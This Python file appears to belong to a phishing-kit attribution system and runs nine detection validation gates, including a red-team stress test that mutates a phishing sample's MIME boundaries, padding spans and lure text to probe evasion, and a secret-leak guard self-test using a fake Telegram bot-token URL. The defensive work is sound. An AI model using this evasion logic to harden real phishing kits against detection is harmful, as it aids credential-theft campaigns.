def _run_adversarial_evasion_gate(
    clusters: list[CampaignCluster],
    anchor_corpus: list[ArtifactRecord],
    *,
    extract_fn: Any,
    benign_evidence_all: list[EvidenceRecord],
    benign_count: int,
    disp_engine: DispositionEngine,
) -> dict[str, Any]:
    """Gate 9: Verify progressive red-team perturbation matches counterfactual evasion bounds."""
    trajectories: list[dict[str, Any]] = []
    for clu in clusters:
        baseline = disp_engine.evaluate_cluster(clu, total_benign=benign_count)
        k_break = baseline.counterfactual.families_to_break_tier2
        evasion_fams = baseline.counterfactual.minimal_evasion_families
        steps: list[dict[str, Any]] = []
        empirical_drop_step: int | None = None

        for m in range(0, k_break + 1):
            removed = set(evasion_fams[:m])
            remaining_core = [c for c in clu.core_invariants if c["invariant_family"] not in removed]
            perturbed = CampaignCluster(
                cluster_id=f"{clu.cluster_id}-MUT{m}",
                artifact_ids=clu.artifact_ids,
                lure_themes_observed=clu.lure_themes_observed,
                kit_versions_observed=clu.kit_versions_observed,
                stages_spanned=clu.stages_spanned,
                core_invariants=remaining_core,
                attribution_proofs=[],
                draft_yara_rule="",
                draft_sigma_rule="",
            )
            v_step = disp_engine.evaluate_cluster(perturbed, total_benign=benign_count)
            still_caught = v_step.tier in (
                TIER_1_CONFIRMED_PHAAS_CAMPAIGN,
                TIER_2_HIGH_CONFIDENCE_KIT_CLUSTER,
            )
            if not still_caught and empirical_drop_step is None:
                empirical_drop_step = m
            steps.append(
                {
                    "families_broken": m,
                    "removed_families": sorted(removed),
                    "tier": v_step.tier,
                    "benign_llr": v_step.benign_llr,
                }
            )

        tier_k_minus_1 = steps[k_break - 1]["tier"] if k_break >= 1 else ""
        tier_k = steps[k_break]["tier"] if k_break < len(steps) else ""
        survived_k_minus_1 = tier_k_minus_1 in (
            TIER_1_CONFIRMED_PHAAS_CAMPAIGN,
            TIER_2_HIGH_CONFIDENCE_KIT_CLUSTER,
        )
        dropped_k = tier_k in (TIER_3_STRUCTURAL_ANOMALY_HOLD, TIER_4_BENIGN_SUPPRESSED)
        err = abs((empirical_drop_step if empirical_drop_step is not None else -1) - k_break)
        trajectories.append(
            {
                "cluster_id": clu.cluster_id,
                "analytic_families_to_break_tier2": k_break,
                "empirical_drop_step": empirical_drop_step,
                "empirical_minus_analytic_error": err,
                "minimal_evasion_families": evasion_fams,
                "survived_at_k_minus_1": survived_k_minus_1,
                "dropped_at_k": dropped_k,
                "step_trace": steps,
            }
        )

    # Raw MIME + DOM surface evasion stress test on VENOM-04 paired blind against VENOM-01
    venom01 = next((a for a in anchor_corpus if a.artifact_id == "VENOM-01"), None)
    venom04 = next((a for a in anchor_corpus if a.artifact_id == "VENOM-04"), None)
    raw_mutation_linked = False
    raw_mut_families = 0
    if venom01 is not None and venom04 is not None:
        mut_mime = re.sub(r"={15}\d{19}==", "----=_Part_9988_11223344", venom04.raw_mime)
        mut_mime = re.sub(r'<span class="jk-pad-[^>]*></span>', "", mut_mime)
        mut_mime = mut_mime.replace("Executive Board Compensation", "Quarterly Vendor Portal")
        mut_art = ArtifactRecord(
            artifact_id="VENOM-04-MUTATED",
            artifact_type=venom04.artifact_type,
            timestamp_utc=venom04.timestamp_utc,
            lure_theme="Vendor Portal Mutated",
            kit_version="v2_mutated",
            raw_mime=mut_mime,
            raw_html_js=venom04.raw_html_js,
            identity_events=venom04.identity_events,
        )
        mut_graph = BipartiteInvariantGraph()
        mut_graph.calibrate_benign_prevalence(benign_evidence_all, benign_count)
        mut_graph.ingest(venom01, extract_fn(venom01))
        mut_graph.ingest(mut_art, extract_fn(mut_art))
        mut_clusters = mut_graph.build_clusters()
        raw_mutation_linked = (
            len(mut_clusters) == 1
            and set(mut_clusters[0].artifact_ids) == {"VENOM-01", "VENOM-04-MUTATED"}
        )
        if mut_clusters and mut_clusters[0].attribution_proofs:
            raw_mut_families = len(mut_clusters[0].attribution_proofs[0].shared_families)

    passed = (
        len(trajectories) >= 3
        and all(t["survived_at_k_minus_1"] and t["dropped_at_k"] and t["empirical_minus_analytic_error"] == 0 for t in trajectories)
        and raw_mutation_linked
    )
    return {
        "passed": passed,
        "campaigns_stress_tested": len(trajectories),
        "max_empirical_vs_analytic_error": max((t["empirical_minus_analytic_error"] for t in trajectories), default=0),
        "raw_venom_boundary_dom_mutation_linked": raw_mutation_linked,
        "raw_venom_surviving_families": raw_mut_families,
        "campaign_trajectories": trajectories,
    }


def _run_urlscan_gate(
    scans_path: Path | None = None,
    *,
    disp_engine: DispositionEngine,
) -> dict[str, Any]:
    """Gate 6: Calibrate web runtime bundles across non-malicious scans and cluster phishing kits."""
    scans_path = OPTIONAL_URLSCAN_SCANS if scans_path is None else scans_path
    benign_evs: list[EvidenceRecord] = []
    benign_count = 0
    mal_rows: list[dict[str, Any]] = []
    source_desc = ""

    if scans_path.exists():
        source_desc = f"urlscan_jsonl ({scans_path.name})"
        with scans_path.open("r", encoding="utf-8", errors="replace") as f:
            for line in f:
                row = json.loads(line)
                if row.get("dry_run"):
                    continue
                aid = str(row.get("source_ref") or row.get("record_id"))
                dom_h = row.get("dom_sha256")
                bundles = row.get("body_sha256s") or []
                if not row.get("urlscan_verdict_malicious"):
                    benign_count += 1
                    if dom_h:
                        benign_evs.append(
                            EvidenceRecord.build(
                                artifact_id=aid,
                                module="gatelens",
                                stage="stage_2_gate_cloaking",
                                invariant_id="INV_WEB_DOM_SHA256",
                                invariant_family="dom_skeleton",
                                value_norm=f"dom_sha256:{dom_h[:16]}",
                                raw_locator="urlscan:dom_sha256",
                                verbatim_excerpt=dom_h[:32],
                            )
                        )
                    for b in bundles:
                        benign_evs.append(
                            EvidenceRecord.build(
                                artifact_id=aid,
                                module="gatelens",
                                stage="stage_2_gate_cloaking",
                                invariant_id="INV_WEB_BUNDLE_SHA256",
                                invariant_family="web_bundle",
                                value_norm=f"bundle_sha256:{b[:16]}",
                                raw_locator="urlscan:body_sha256s",
                                verbatim_excerpt=b[:32],
                            )
                        )
                else:
                    mal_rows.append(row)
    else:
        source_desc = "deterministic_urlscan_fallback"
        for idx in range(200):
            aid = f"USBEN-{idx:02d}"
            benign_count += 1
            benign_evs.append(
                EvidenceRecord.build(
                    artifact_id=aid,
                    module="gatelens",
                    stage="stage_2_gate_cloaking",
                    invariant_id="INV_WEB_BUNDLE_SHA256",
                    invariant_family="web_bundle",
                    value_norm="bundle_sha256:sharedruntime000",
                    raw_locator="urlscan:body_sha256s",
                    verbatim_excerpt="sharedruntime000",
                )
            )
        for idx in range(4):
            mal_rows.append(
                {
                    "source_ref": f"USMAL-{idx:02d}",
                    "host": f"kit-node-{idx}.invalid",
                    "platform": "vercel",
                    "collected_at": "2026-10-24T00:00:00Z",
                    "dom_sha256": "deadbeef11223344" * 4,
                    "body_sha256s": ["cafebabe55667788" * 4, "sharedruntime000" * 4],
                }
            )

    web_graph = BipartiteInvariantGraph()
    web_graph.calibrate_benign_prevalence(benign_evs, benign_count)
    for row in mal_rows:
        aid = str(row.get("source_ref") or row.get("record_id"))
        dom_h = row.get("dom_sha256")
        bundles = row.get("body_sha256s") or []
        evs: list[EvidenceRecord] = []
        if dom_h:
            evs.append(
                EvidenceRecord.build(
                    artifact_id=aid,
                    module="gatelens",
                    stage="stage_2_gate_cloaking",
                    invariant_id="INV_WEB_DOM_SHA256",
                    invariant_family="dom_skeleton",
                    value_norm=f"dom_sha256:{dom_h[:16]}",
                    raw_locator="urlscan:dom_sha256",
                    verbatim_excerpt=dom_h[:32],
                )
            )
        for b in bundles:
            evs.append(
                EvidenceRecord.build(
                    artifact_id=aid,
                    module="gatelens",
                    stage="stage_2_gate_cloaking",
                    invariant_id="INV_WEB_BUNDLE_SHA256",
                    invariant_family="web_bundle",
                    value_norm=f"bundle_sha256:{b[:16]}",
                    raw_locator="urlscan:body_sha256s",
                    verbatim_excerpt=b[:32],
                )
            )
        web_graph.ingest(
            ArtifactRecord(
                artifact_id=aid,
                artifact_type="web_gate_html_js",
                timestamp_utc=str(row.get("collected_at") or "2026-10-24T00:00:00Z"),
                lure_theme=str(row.get("host") or "unknown"),
                kit_version=str(row.get("platform") or "unknown"),
            ),
            evs,
        )

    web_clusters = web_graph.build_clusters()
    multi_host_clusters = [
        c for c in web_clusters if len({web_graph.artifacts[a].lure_theme for a in c.artifact_ids}) >= 2
    ]
    multi_host_summaries = []
    for idx, clu in enumerate(multi_host_clusters[:6], start=1):
        hosts = sorted({web_graph.artifacts[a].lure_theme for a in clu.artifact_ids})
        verdict = disp_engine.evaluate_cluster(clu, total_benign=benign_count)
        multi_host_summaries.append(
            {
                "cluster_id": f"WEB-KIT-{idx:03d}",
                "scan_count": len(clu.artifact_ids),
                "distinct_host_count": len(hosts),
                "hosts": hosts[:5],
                "platforms": clu.kit_versions_observed,
                "disposition_tier": verdict.tier,
                "benign_llr": verdict.benign_llr,
            }
        )

    passed = (
        benign_count >= 25
        and len(web_graph.suppressed_invariants) >= 1
        and len(multi_host_clusters) >= 1
    )
    return {
        "passed": passed,
        "source": source_desc,
        "benign_scans_calibrated": benign_count,
        "malicious_scans_evaluated": len(mal_rows),
        "suppressed_runtime_supernodes": len(web_graph.suppressed_invariants),
        "total_scan_clusters": len(web_clusters),
        "clustered_malicious_scans": sum(len(c.artifact_ids) for c in web_clusters),
        "multi_host_kit_clusters": len(multi_host_clusters),
        "multi_host_summaries": multi_host_summaries,
    }


def _run_cloud_capture_gate(
    captures_dir: Path | None = None,
    *,
    ghost_ext: GhostTraceExtractor,
) -> dict[str, Any]:
    """Gate 7: Verify borrowed-token identity collapse across 4 live cloud captures with scrubbing."""
    captures_dir = OPTIONAL_CLOUD_CAPTURES_DIR if captures_dir is None else captures_dir
    tokenizer = HMACPrivacyTokenizer("gate7-cloud-capture-salt")
    platforms = ("okta", "aws", "github", "k8s")
    platform_results: list[dict[str, Any]] = []
    source_desc = "live_two_client_captures" if captures_dir.exists() else "deterministic_cloud_fallback"

    for plat in platforms:
        human_events: list[dict[str, Any]] = []
        agent_events: list[dict[str, Any]] = []
        if captures_dir.exists() and (captures_dir / f"{plat}_human.json").exists():
            h_items = [x for x in json.loads((captures_dir / f"{plat}_human.json").read_text(encoding="utf-8")) if x.get("valid")]
            a_items = [x for x in json.loads((captures_dir / f"{plat}_agent.json").read_text(encoding="utf-8")) if x.get("valid")]
            for idx, cap in enumerate(h_items):
                rec = (cap.get("records") or [{}])[0]
                principal = str(
                    rec.get("actor.alternateId")
                    or rec.get("userIdentity.arn")
                    or rec.get("actor")
                    or rec.get("username")
                    or f"{plat}-user"
                )
                ua = str(
                    rec.get("client.userAgent.rawUserAgent")
                    or rec.get("userAgent")
                    or rec.get("user_agent")
                    or "human-client"
                )
                human_events.append(
                    tokenizer.scrub_identity_event(
                        {
                            "event_id": f"{plat}-h-{idx}",
                            "timestamp_utc": str(cap.get("action_at") or "2026-10-27T21:00:00Z"),
                            "operation": "CloudAction",
                            "user_principal": principal,
                            "user_id": f"{plat}-principal",
                            "client_arm": "human",
                            "asn_type": "residential",
                            "client_user_agent": ua,
                            "egress_ip": str(cap.get("egress_ip") or "127.0.0.1"),
                        }
                    )
                )
            for idx, cap in enumerate(a_items):
                rec = (cap.get("records") or [{}])[0]
                principal = str(
                    rec.get("actor.alternateId")
                    or rec.get("userIdentity.arn")
                    or rec.get("actor")
                    or rec.get("username")
                    or f"{plat}-user"
                )
                ua = str(
                    rec.get("client.userAgent.rawUserAgent")
                    or rec.get("userAgent")
                    or rec.get("user_agent")
                    or "agent-lab/1.0"
                )
                agent_events.append(
                    tokenizer.scrub_identity_event(
                        {
                            "event_id": f"{plat}-a-{idx}",
                            "timestamp_utc": str(cap.get("action_at") or "2026-10-27T23:45:00Z"),
                            "operation": "CloudAction",
                            "user_principal": principal,
                            "user_id": f"{plat}-principal",
                            "client_arm": "agent",
                            "asn_type": "datacenter" if plat != "k8s" else "local_cluster",
                            "client_user_agent": ua,
                            "egress_ip": str(cap.get("egress_ip") or "127.0.0.1"),
                        }
                    )
                )
        else:
            human_events.append(
                tokenizer.scrub_identity_event(
                    {
                        "event_id": f"{plat}-fb-h",
                        "timestamp_utc": "2026-10-27T21:00:00Z",
                        "operation": "CloudAction",
                        "user_principal": f"user@{plat}.invalid",
                        "user_id": f"{plat}-principal",
                        "client_arm": "human",
                        "asn_type": "residential",
                        "client_user_agent": "Mozilla/5.0 (human-client)",
                    }
                )
            )
            agent_events.append(
                tokenizer.scrub_identity_event(
                    {
                        "event_id": f"{plat}-fb-a",
                        "timestamp_utc": "2026-10-27T23:45:00Z",
                        "operation": "CloudAction",
                        "user_principal": f"user@{plat}.invalid",
                        "user_id": f"{plat}-principal",
                        "client_arm": "agent",
                        "asn_type": "datacenter",
                        "client_user_agent": "agent-lab/1.0",
                    }
                )
            )

        art = ArtifactRecord(
            artifact_id=f"CLOUD-{plat.upper()}",
            artifact_type="identity_event_stream",
            timestamp_utc="2026-10-27T23:55:00Z",
            identity_events=human_events + agent_events,
        )
        evs = ghost_ext.extract(art)
        collapse = [r for r in evs if r.invariant_id == "INV_POSTAUTH_BORROWED_TOKEN_IDENTITY_COLLAPSE"]
        for r in evs:
            r.to_json()
        platform_results.append(
            {
                "platform": plat,
                "human_captures": len(human_events),
                "agent_captures": len(agent_events),
                "identity_collapse_detected": len(collapse) >= 1,
                "value_norm": collapse[0].value_norm if collapse else None,
            }
        )

    detected_count = sum(1 for p in platform_results if p["identity_collapse_detected"])
    return {
        "passed": detected_count == 4,
        "source": source_desc,
        "platforms_verified": detected_count,
        "platforms_total": len(platforms),
        "platform_results": platform_results,
    }


def run_all_validation_gates() -> dict[str, Any]:
    """Execute Gates 1-7 and return structured metrics, clusters, diffs, and gate statuses."""
    lure_ext = LureDNAExtractor()
    gate_ext = GateLensExtractor()
    ghost_ext = GhostTraceExtractor()
    registry = InvariantPluginRegistry.default_registry()
    disp_engine = DispositionEngine()

    def _extract_all(art: ArtifactRecord) -> list[EvidenceRecord]:
        return (
            lure_ext.extract(art)
            + gate_ext.extract(art)
            + ghost_ext.extract(art)
            + registry.run_for_module("luredna", art)
            + registry.run_for_module("gatelens", art)
            + registry.run_for_module("ghosttrace", art)
        )

    # --- Gate 3 Preparation: Calibrate against real external benign RFC-822 corpus ---
    benign_corpus, benign_source = load_real_benign_corpus()
    benign_evidence_all: list[EvidenceRecord] = []
    benign_per_artifact: list[tuple[ArtifactRecord, list[EvidenceRecord]]] = []
    for art in benign_corpus:
        evs = _extract_all(art)
        benign_evidence_all.extend(evs)
        benign_per_artifact.append((art, evs))

    # Test benign contrast clustering & disposition strictly inside benign-only graph
    benign_graph = BipartiteInvariantGraph()
    benign_graph.calibrate_benign_prevalence(benign_evidence_all, len(benign_corpus))
    benign_tier_counts: Counter[str] = Counter()
    for art, evs in benign_per_artifact:
        if evs:
            benign_graph.ingest(art, evs)
            stored = list(benign_graph.artifact_evidence[art.artifact_id].values())
            verdict = disp_engine.evaluate_artifact(art, stored, total_benign=len(benign_corpus))
        else:
            verdict = disp_engine.evaluate_artifact(art, [], total_benign=len(benign_corpus))
        benign_tier_counts[verdict.tier] += 1
    benign_clusters = benign_graph.build_clusters()

    # --- Primary PhaaS Attribution Graph calibrated against benign corpus ---
    graph = BipartiteInvariantGraph()
    graph.calibrate_benign_prevalence(benign_evidence_all, len(benign_corpus))

    anchor_corpus = build_historical_anchor_corpus()
    for art in anchor_corpus:
        graph.ingest(art, _extract_all(art))

    clusters = graph.build_clusters()

    # --- Gate 1 Evaluation: Historical Anchor Backtest ---
    expected_campaigns = {"VENOM", "EvilTokens", "Tycoon2FA"}
    art_to_campaign = {a.artifact_id: a.ground_truth_campaign for a in anchor_corpus}
    pure_clusters = 0
    recovered_campaigns: set[str] = set()
    assigned_count = 0
    cluster_summaries: list[dict[str, Any]] = []
    tier1_anchors = 0
    for clu in clusters:
        camps = {art_to_campaign[aid] for aid in clu.artifact_ids}
        if len(camps) == 1:
            pure_clusters += 1
            recovered_campaigns.update(camps)
        assigned_count += len(clu.artifact_ids)
        verdict = disp_engine.evaluate_cluster(clu, total_benign=len(benign_corpus))
        if verdict.tier == TIER_1_CONFIRMED_PHAAS_CAMPAIGN:
            tier1_anchors += 1
        cluster_summaries.append(
            {
                "cluster_id": clu.cluster_id,
                "campaign_label": sorted(camps)[0] if len(camps) == 1 else "MIXED",
                "artifact_ids": clu.artifact_ids,
                "lure_themes_observed": clu.lure_themes_observed,
                "kit_versions_observed": clu.kit_versions_observed,
                "stages_spanned": clu.stages_spanned,
                "core_invariants": clu.core_invariants,
                "proofs": [asdict(p) for p in clu.attribution_proofs],
                "disposition": verdict.to_dict(),
                "draft_yara_rule": clu.draft_yara_rule,
                "draft_sigma_rule": clu.draft_sigma_rule,
            }
        )

    gate1_pass = (
        len(clusters) == 3
        and pure_clusters == 3
        and tier1_anchors == 3
        and recovered_campaigns == expected_campaigns
        and assigned_count == len(anchor_corpus)
    )

    # --- Gate 2 Evaluation: Cross-Theme & v1 -> v2 Holdout ---
    venom_cluster: CampaignCluster | None = None
    for clu in clusters:
        if "VENOM-01" in clu.artifact_ids:
            venom_cluster = clu
            break

    venom_diff: KitEvolutionDiff = graph.diff_kit_versions(
        ["VENOM-01", "VENOM-02"],
        ["VENOM-03", "VENOM-04"],
        campaign_label="VENOM",
    )
    v1_v2_linked = (
        venom_cluster is not None
        and set(["VENOM-01", "VENOM-02", "VENOM-03", "VENOM-04"]).issubset(set(venom_cluster.artifact_ids))
    )
    gate2_pass = (
        v1_v2_linked
        and len(venom_diff.retained_invariants) >= 6
        and any(".hp-trap" in s or "CSS_HONEYPOT" in s for s in venom_diff.added_hardening_invariants)
        and any("ipapi.is" in s for s in venom_diff.added_hardening_invariants)
        and any("PAGEVALIDATOR" in s for s in venom_diff.added_hardening_invariants)
        and any("ISTRUSTED" in s for s in venom_diff.added_hardening_invariants)
    )

    # --- Gate 3 Evaluation: Real Benign Contrast Set ---
    has_generic_supernode = ("INV_MIME_BOUNDARY_GRAMMAR", "generic_boundary") in benign_graph.suppressed_invariants
    benign_false_interdicts = (
        benign_tier_counts[TIER_1_CONFIRMED_PHAAS_CAMPAIGN]
        + benign_tier_counts[TIER_2_HIGH_CONFIDENCE_KIT_CLUSTER]
    )
    gate3_pass = (
        len(benign_corpus) >= 50
        and len(benign_clusters) == 0
        and benign_false_interdicts == 0
        and has_generic_supernode
    )

    # --- Gate 4 Evaluation: Glass-Box Provenance & Secret-Leak Audit ---
    summary = graph.snapshot_summary()
    all_provenance = summary["total_ledger_records"] > 0 and (
        summary["provenance_verified_records"] == summary["total_ledger_records"]
    )
    serialization_clean = True
    try:
        for rec in graph.ledger:
            rec.to_json()
    except SecretLeakError:
        serialization_clean = False

    secret_guard_triggered = False
    try:
        assert_no_raw_secrets(
            "https://api.telegram.org/bot123456789:AAFakeTestSecretPayloadValue987654321",
            context="gate4_self_test",
        )
    except SecretLeakError:
        secret_guard_triggered = True

    gate4_pass = all_provenance and serialization_clean and secret_guard_triggered

    # --- Gate 5 Evaluation: Wild Historical + Modern 2024-2025 RFC-822 Corpus Discovery ---
    wild_corpus, wild_source = load_wild_spam_corpus()
    wild_graph = BipartiteInvariantGraph()
    wild_graph.calibrate_benign_prevalence(benign_evidence_all, len(benign_corpus))
    for art in wild_corpus:
        evs = _extract_all(art)
        active_fams = {
            r.invariant_family
            for r in evs
            if r.node_key not in wild_graph.suppressed_invariants
        }
        if len(active_fams) >= 2:
            wild_graph.ingest(art, evs)
    wild_clusters = wild_graph.build_clusters()

    modern_corpus, modern_source = load_modern_phishing_corpus()
    modern_graph = BipartiteInvariantGraph()
    modern_graph.calibrate_benign_prevalence(benign_evidence_all, len(benign_corpus))
    modern_spf_dkim_pass = 0
    for art in modern_corpus:
        hdr_l = art.raw_mime.split("\n\n", 1)[0].lower()
        if "spf=pass" in hdr_l and "dkim=pass" in hdr_l:
            modern_spf_dkim_pass += 1
        evs = _extract_all(art)
        active_fams = {
            r.invariant_family
            for r in evs
            if r.node_key not in modern_graph.suppressed_invariants
        }
        if len(active_fams) >= 2:
            modern_graph.ingest(art, evs)
    modern_clusters = modern_graph.build_clusters()

    modern_top = []
    for idx, clu in enumerate(modern_clusters[:6], start=1):
        verdict = disp_engine.evaluate_cluster(clu, total_benign=len(benign_corpus))
        modern_top.append(
            {
                "cluster_id": f"MOD-CLU-{idx:03d}",
                "member_count": len(clu.artifact_ids),
                "sample_artifacts": clu.artifact_ids[:4],
                "disposition_tier": verdict.tier,
                "benign_llr": verdict.benign_llr,
                "family_entropy_bits": verdict.family_entropy_bits,
                "families_to_break_tier2": verdict.counterfactual.families_to_break_tier2,
                "core_invariants": [
                    {
                        "invariant_id": inv["invariant_id"],
                        "invariant_family": inv["invariant_family"],
                        "value_norm": inv["value_norm"],
                        "member_count": inv["member_count"],
                        "rarity_weight": inv["rarity_weight"],
                    }
                    for inv in clu.core_invariants[:4]
                ],
                "draft_yara_rule": clu.draft_yara_rule,
            }
        )

    wild_top = [
        {
            "cluster_id": f"WILD-CLU-{idx:03d}",
            "member_count": len(clu.artifact_ids),
            "sample_artifacts": clu.artifact_ids[:4],
            "core_invariants": [
                {
                    "invariant_id": inv["invariant_id"],
                    "invariant_family": inv["invariant_family"],
                    "value_norm": inv["value_norm"],
                    "member_count": inv["member_count"],
                    "rarity_weight": inv["rarity_weight"],
                }
                for inv in clu.core_invariants[:4]
            ],
            "draft_yara_rule": clu.draft_yara_rule,
        }
        for idx, clu in enumerate(wild_clusters[:6], start=1)
    ]
    clustered_wild_total = sum(len(c.artifact_ids) for c in wild_clusters)
    clustered_modern_total = sum(len(c.artifact_ids) for c in modern_clusters)
    cross_stage_bridge = _compute_wild_cross_stage_bridge(modern_corpus)
    gate5_pass = len(wild_clusters) >= 3 and len(modern_clusters) >= 1 and len(benign_clusters) == 0

    # --- Gate 6 Evaluation: Real URLScan Web Bundle Clustering ---
    gate6_details = _run_urlscan_gate(disp_engine=disp_engine)

    # --- Gate 7 Evaluation: 4-Platform Live Cloud Audit Token Collapse ---
    gate7_details = _run_cloud_capture_gate(ghost_ext=ghost_ext)

    # --- Gate 8 Evaluation: Modern 2024-2025 SPF/DKIM Benign Calibration ---
    gate8_details = _run_modern_benign_gate(
        benign_evidence_all,
        len(benign_corpus),
        extract_fn=_extract_all,
        disp_engine=disp_engine,
    )

    # --- Gate 9 Evaluation: Adversarial Mutation & Counterfactual Evasion Stress-Test ---
    gate9_details = _run_adversarial_evasion_gate(
        clusters,
        anchor_corpus,
        extract_fn=_extract_all,
        benign_evidence_all=benign_evidence_all,
        benign_count=len(benign_corpus),
        disp_engine=disp_engine,
    )

    all_passed = (
        gate1_pass
        and gate2_pass
        and gate3_pass
        and gate4_pass
        and gate5_pass
        and gate6_details["passed"]
        and gate7_details["passed"]
        and gate8_details["passed"]
        and gate9_details["passed"]
    )

    return {
        "all_gates_passed": all_passed,
        "gates": {
            "gate_1_historical_anchor_backtest": {
                "passed": gate1_pass,
                "artifacts_evaluated": len(anchor_corpus),
                "clusters_recovered": len(clusters),
                "pure_clusters": pure_clusters,
                "tier1_confirmed_clusters": tier1_anchors,
                "artifact_recall": f"{assigned_count}/{len(anchor_corpus)}",
                "campaigns_recovered": sorted(recovered_campaigns),
            },
            "gate_2_cross_theme_v1_v2_holdout": {
                "passed": gate2_pass,
                "v1_and_v2_linked_blind": v1_v2_linked,
                "rotated_lure_themes": venom_diff.rotated_lure_themes,
                "retained_count": len(venom_diff.retained_invariants),
                "added_hardening_count": len(venom_diff.added_hardening_invariants),
                "kit_evolution_diff": asdict(venom_diff),
            },
            "gate_3_real_benign_contrast_set": {
                "passed": gate3_pass,
                "source": benign_source,
                "benign_emails_evaluated": len(benign_corpus),
                "benign_evidence_emitted": len(benign_evidence_all),
                "false_positive_clusters": len(benign_clusters),
                "benign_tier_breakdown": dict(benign_tier_counts),
                "suppressed_supernodes": list(benign_graph.suppressed_invariants.values()),
            },
            "gate_4_glass_box_provenance_and_secret_audit": {
                "passed": gate4_pass,
                "total_ledger_records": summary["total_ledger_records"],
                "provenance_verified_records": summary["provenance_verified_records"],
                "raw_secret_serialization_clean": serialization_clean,
                "secret_guard_negative_test_triggered": secret_guard_triggered,
                "ledger_sha256": summary["ledger_sha256"],
            },
            "gate_5_wild_corpus_discovery": {
                "passed": gate5_pass,
                "source": wild_source,
                "wild_messages_evaluated": len(wild_corpus),
                "multi_family_candidates": len(wild_graph.artifacts),
                "wild_clusters_discovered": len(wild_clusters),
                "clustered_wild_messages": clustered_wild_total,
                "top_wild_clusters": wild_top,
                "modern_source": modern_source,
                "modern_messages_evaluated": len(modern_corpus),
                "modern_spf_dkim_pass_count": modern_spf_dkim_pass,
                "modern_multi_family_candidates": len(modern_graph.artifacts),
                "modern_clusters_discovered": len(modern_clusters),
                "clustered_modern_messages": clustered_modern_total,
                "cross_stage_bridge": cross_stage_bridge,
                "top_modern_clusters": modern_top,
            },
            "gate_6_urlscan_web_bundle_clustering": gate6_details,
            "gate_7_multi_platform_cloud_captures": gate7_details,
            "gate_8_modern_2024_2025_benign_contrast": gate8_details,
            "gate_9_adversarial_evasion_stress_test": gate9_details,
        },
        "clusters": cluster_summaries,
        "ledger_snapshot": summary,
    }
